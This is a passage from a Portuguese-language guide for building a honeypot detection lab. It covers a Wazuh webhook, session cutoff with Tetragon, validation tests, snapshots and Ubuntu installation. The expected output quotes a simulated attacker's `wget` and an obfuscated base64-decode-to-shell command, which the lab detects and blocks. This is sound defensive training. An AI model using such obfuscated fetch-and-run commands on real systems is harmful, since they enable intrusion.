**Se o `testar` der erro de endereço proibido** (`host is denied`, `localhost`) **ou não chegar nada no receptor**, o indexer recusou o `127.0.0.1`. Faça o receptor escutar também no IP da VM 102 e aponte o canal para ele:

```bash
# [102] (so se o teste acima falhou)
. ~/lab.env
echo "ESCUTA=\"127.0.0.1 $IP_102\"" | sudo tee /etc/default/hp-webhook-receptor && sudo systemctl restart hp-webhook-receptor
sudo hp-canal-webhook criar "http://$IP_102:8099/notifications" && sudo hp-canal-webhook testar
```

Anote no relatório qual dos dois funcionou. No painel, o canal aparece em **Explore → Notifications → Channels** como `hp-webhook-receptor`. Como usá-lo para mandar uma mensagem sua (monitor): [`docs/OPERACAO.md`](docs/OPERACAO.md), "Webhook".

### 7.3 Corte de sessão

Sem política, o corte se recusa a ligar:

```bash
# [101] (root)
hp-periodo corte on
```

**Deve aparecer:** `AVISO: nenhuma politica em /usr/local/lib/hp/corte: o corte nao foi ligado`.

Com o exemplo:

```bash
# [101] (root)
. /etc/hp/lab.env; install -m 644 /home/$ADMIN_L1/exemplos-politicas/corte-sessao.yaml /usr/local/lib/hp/corte/
hp-politicas-hash && hp-periodo corte on
```

**Deve aparecer:** `corte: ON (politica corte-sessao=carregada, servico=active)`.

```bash
# [ATK]
python3 ~/atacante.py --perfil B --variante wget --repeticoes 3
python3 ~/atacante.py --perfil B --variante ofuscada
```

**Deve aparecer:** em cada sessão, a linha `2 wget …` (ou `2 echo d2dl… | base64 -d | sh`) termina em `SESSAO CAIU`.

```bash
# [101] (root)
grep -c '"evento": *"cortada"' /var/log/hp/corte-sessao.log
hp-periodo corte off
rm -f /usr/local/lib/hp/corte/*.yaml && hp-politicas-hash
```

**Deve aparecer:** pelo menos `4`, `corte: OFF` e `/usr/local/lib/hp/corte: vazia`. **No painel:** 110050 (o Tetragon matou o `wget`) e 110051 (sessão cortada).

**Snapshot:**
> **No Proxmox:** [PVE] `qm snapshot 101 fase7-resposta && qm snapshot 102 fase7-resposta`
> **No VirtualBox:** [WIN] `& $VBM snapshot EBPF take fase7-resposta; & $VBM snapshot wazuh take fase7-resposta`

---

## Fase 8. Validação e "ouro" (30 min)

Rode os testes do [`docs/TESTES.md`](docs/TESTES.md), na ordem:
1. **T1** `hp-verifica-l1`: 38 OK.
2. **T2** a regra no `wazuh-logtest` (o mesmo do aceite da Fase 5).
3. **T3** perfil A e a busca pelo marcador.
4. **T4** perfil B, as três variantes, com o corte desligado.
5. **T5** como diferenciar os atacantes no painel.

Depois, deixe o lab **em repouso**:

```bash
# [101] (root)
hp-periodo monitoramento >/dev/null; hp-periodo corte off; hp-periodo status
hp-verifica-l1 | tail -5
```

**Deve aparecer:** a lista de políticas vazia, `corte: OFF` e `RESULTADO: tudo OK`.

**Snapshot "ouro"** (com o atacante desligado):
> **No Proxmox:** [PVE] `pct stop 103 2>/dev/null; qm snapshot 101 ouro-$(date +%Y%m%d) && qm snapshot 102 ouro-$(date +%Y%m%d) && pct snapshot 103 ouro-$(date +%Y%m%d) && qm listsnapshot 101 | tail -2`
> **No VirtualBox:** [WIN] `$o = "ouro-" + (Get-Date -Format yyyyMMdd); foreach ($v in 'EBPF','wazuh','atacante') { & $VBM snapshot $v take $o }; & $VBM snapshot EBPF list`

O snapshot **ouro** é o ponto para onde você sempre pode voltar com o lab limpo e funcionando.

## Pronto: como saber que deu certo

- [ ] O painel abre, e em **Agents** o `honeypot` aparece **Active**.
- [ ] `hp-verifica-l1` (VM 101) termina com `RESULTADO: tudo OK`.
- [ ] O evento de exemplo dá `110010` no `wazuh-logtest`.
- [ ] O perfil A aparece no painel (110040 e o marcador 110300).
- [ ] A escalada rodou (aviso com a pasta vazia; 4 políticas com o exemplo).
- [ ] O webhook recebeu pelos dois caminhos (`/wazuh` e `/notifications`).
- [ ] O corte derrubou as sessões com `wget` e com a variante ofuscada.
- [ ] As pastas `contencao` e `corte` estão vazias, e os snapshots `ouro-…` existem.

Para operar o lab no dia a dia, veja o [`docs/OPERACAO.md`](docs/OPERACAO.md). Para escrever as suas políticas e regras: [`kit/exemplos-politicas/README.md`](kit/exemplos-politicas/README.md) e [`docs/REGRAS.md`](docs/REGRAS.md).

---

## Anexo: o instalador do Ubuntu, tela a tela

Vale para o Ubuntu Server 26.04 (VM 101) e 24.04 (VM 102 e atacante, só no VirtualBox). Use o **teclado**: setas, Tab, Enter e Espaço para marcar. **[a confirmar]** os nomes exatos das telas.

**Valores de cada máquina:**

| Campo | VM 101 | VM 102 (VirtualBox) | atacante (VirtualBox) |
|---|---|---|---|
| Interface de rede | Proxmox: `ens18`; VirtualBox: `enp0s3` | `enp0s3` | `enp0s3` |
| Subnet | Proxmox: a rede de casa com a máscara (ex.: `192.168.0.0/24`); VirtualBox: `10.0.50.0/24` | `10.0.50.0/24` | `10.0.50.0/24` |
| Address | `IP_101` | `IP_102` | `IP_103` |
| Gateway | `GW` | `GW` (`10.0.50.1`) | `GW` (`10.0.50.1`) |
| Name servers | `DNS` (`1.1.1.1`) | `1.1.1.1` | `1.1.1.1` |
| Your server's name | `EBPF` | `wazuh` | `atacante` |
| Pick a username | `ADMIN_L1` | `ADMIN_102` | `ADMIN_103` |

**As telas:**

| Tela | O que fazer |
|---|---|
| Language | `English` (ou Português) → Enter |
| Keyboard | o layout do seu teclado (ex.: `Portuguese (Brazil)`) → **Done** |
| Type of installation | **Ubuntu Server** (não o "minimized") → **Done** |
| Network | na interface da tabela, **Edit IPv4** → Method **Manual**. Preencha **Subnet**, **Address**, **Gateway** e **Name servers** da tabela; **Search domains** vazio → **Save** → **Done**. Antes do Done, a linha da interface deve mostrar `static <Address>/24` |
| Proxy | vazio → **Done** |
| Ubuntu archive mirror | troque pelo `MIRROR` do `lab.env` (ex.: `http://br.archive.ubuntu.com/ubuntu`), espere "This mirror location passed tests" → **Done** |
| Guided storage | **Use an entire disk**, **Set up this disk as an LVM group** marcado → **Done**; na tela seguinte, **Done**; na confirmação, **Continue** |
| Profile | Your name: qualquer; Server name e username: da tabela; senha forte (guarde no cofre) → **Done** |
| Ubuntu Pro | **Skip for now** → Continue |
| SSH | marque **Install OpenSSH server** e **Allow password authentication over SSH**; não importe chaves → **Done** |
| Featured snaps | nenhum → **Done** |
| Installing | espere (~10 min) até **Reboot Now** |

- **A barra `/` não sai no console?** (comum com teclado ABNT2 no console do navegador do Proxmox) Tente, nesta ordem: a tecla `/` do **teclado numérico**; **AltGr+Q**; a tecla à esquerda do Shift direito. **[a confirmar]** qual delas funciona.
- Se aparecer "Please remove the installation medium, then press ENTER", apenas tecle Enter. No VirtualBox, a ISO sai sozinha **[a confirmar]**; se a VM voltar ao instalador, desligue-a e, em **Configurações → Armazenamento**, remova o disco do controlador óptico.
- **Deve aparecer**, depois do reboot: `<Server name> login:`.
